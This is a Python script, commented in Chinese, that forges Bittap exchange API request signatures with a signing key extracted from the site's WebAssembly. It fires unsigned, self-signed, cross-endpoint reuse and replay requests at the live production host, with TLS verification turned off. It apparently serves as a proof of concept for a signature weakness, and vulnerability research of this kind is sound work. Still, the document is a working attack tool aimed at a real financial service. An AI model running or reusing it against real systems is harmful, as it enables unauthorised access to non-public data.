#!/usr/bin/env python3
# bittap X-BT-SIGN 离线复算 + 三态/重放/跨接口复用对照
# 用法：
#   export BT_SIGN_KEY='<从 wasm_sign_bg.*.wasm 提取的生产 key>'
#   export BT_APIKEY='<X-BT-APIKEY 值>'
#   python3 bittap_xbt_sign_forge.py [--path /earn/api/v1/setting/list] [--host https://api.bittap.com]
# 依赖：仅标准库
import hmac, hashlib, json, os, random, ssl, string, sys, time, urllib.error, urllib.request

HOST = "https://api.bittap.com"
KEY = os.environ.get("BT_SIGN_KEY", "").encode()   # 生产签名 key，从 wasm 现取，不入库原值
APIKEY = os.environ.get("BT_APIKEY", "")           # 公开客户端 apikey，从 wasm/前端现取
UA = "Mozilla/5.0"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE


def canon(params=None, ts=None, nonce=None):
    """签名原文：排序后的 query 参数 + &timestamp=<ms>&nonce=<nonce>。
    无 query 参数时仍以 '&' 开头，这是最容易踩的坑。"""
    s = "&".join(f"{k}={v}" for k, v in sorted((params or {}).items()))
    return (s + "&" if s else "&") + f"timestamp={ts}&nonce={nonce}"


def make_headers(params=None, token=None, sign=True, reuse=None):
    if reuse is not None:                 # 原样重放同一组头
        return dict(reuse)
    ts = str(int(time.time() * 1000))     # 毫秒！
    nonce = "".join(random.choice(string.ascii_letters + string.digits) for _ in range(16))
    h = {
        "X-BT-APIKEY": APIKEY,
        "Client-Type": "pc",
        "Accept-Language": "en-US",
        "User-Agent": UA,
        "Content-Type": "application/json",
    }
    if sign:
        h["X-BT-SIGN"] = hmac.new(KEY, canon(params, ts, nonce).encode(), hashlib.sha256).hexdigest()
        h["X-BT-NONCE"] = nonce
        h["X-BT-TS"] = ts
    if token is not None:
        h["Authorization"] = token
    return h


def go(path, headers=None, method="GET", body=None):
    url = HOST + path
    req = urllib.request.Request(url, headers=headers or {}, method=method,
                                 data=body.encode() if body else None)
    try:
        with urllib.request.urlopen(req, timeout=20, context=ctx) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return "ERR", str(e)


def show(tag, res, n=400):
    body = res[1] or ""
    print(f"\n### {tag}\nSTATUS {res[0]}\n{body[:n]}")


def main():
    if not KEY or not APIKEY:
        sys.exit("请先 export BT_SIGN_KEY / BT_APIKEY（从目标 wasm 与前端取，见 usage）")
    path = "/earn/api/v1/setting/list"
    if "--path" in sys.argv:
        path = sys.argv[sys.argv.index("--path") + 1]
    global HOST
    if "--host" in sys.argv:
        HOST = sys.argv[sys.argv.index("--host") + 1]

    # A 阴性对照：完全不带签名头
    show("A unsigned -> /ucenter/api/v1/user/open/api/list",
         go("/ucenter/api/v1/user/open/api/list", {"User-Agent": UA}))
    # B 自算签名、无用户 token
    show("B signed,no token -> /ucenter/api/v1/user/open/api/list",
         go("/ucenter/api/v1/user/open/api/list", make_headers(token=None)))
    # C 自算签名打非 public 业务接口（有数据即证明签名层是唯一防线）
    h = make_headers(token=None)
    show("C signed,no token -> " + path, go(path, h), 1200)
    # D 跨接口复用同一组签名头（签名不绑定 path/method）
    show("D same headers -> /ucenter/api/v1/user/open/api/list",
         go("/ucenter/api/v1/user/open/api/list", h), 300)
    # E nonce/timestamp 重放
    r1 = go(path, h)
    r2 = go(path, h)
    print("\n### E replay same TS/NONCE/SIGN")
    print("first ", r1[0], (r1[1] or "")[:120])
    print("second", r2[0], (r2[1] or "")[:120])
    # 结论打印
    print("\n判据：A=410002 invalid.api.key（强制签名） / B=400020 Not logged in（签名已过） / "
          "C code 0（非 public 数据） / D 同值通过（不绑 path） / E 两次同值通过（nonce 未消费）")


if __name__ == "__main__":
    main()
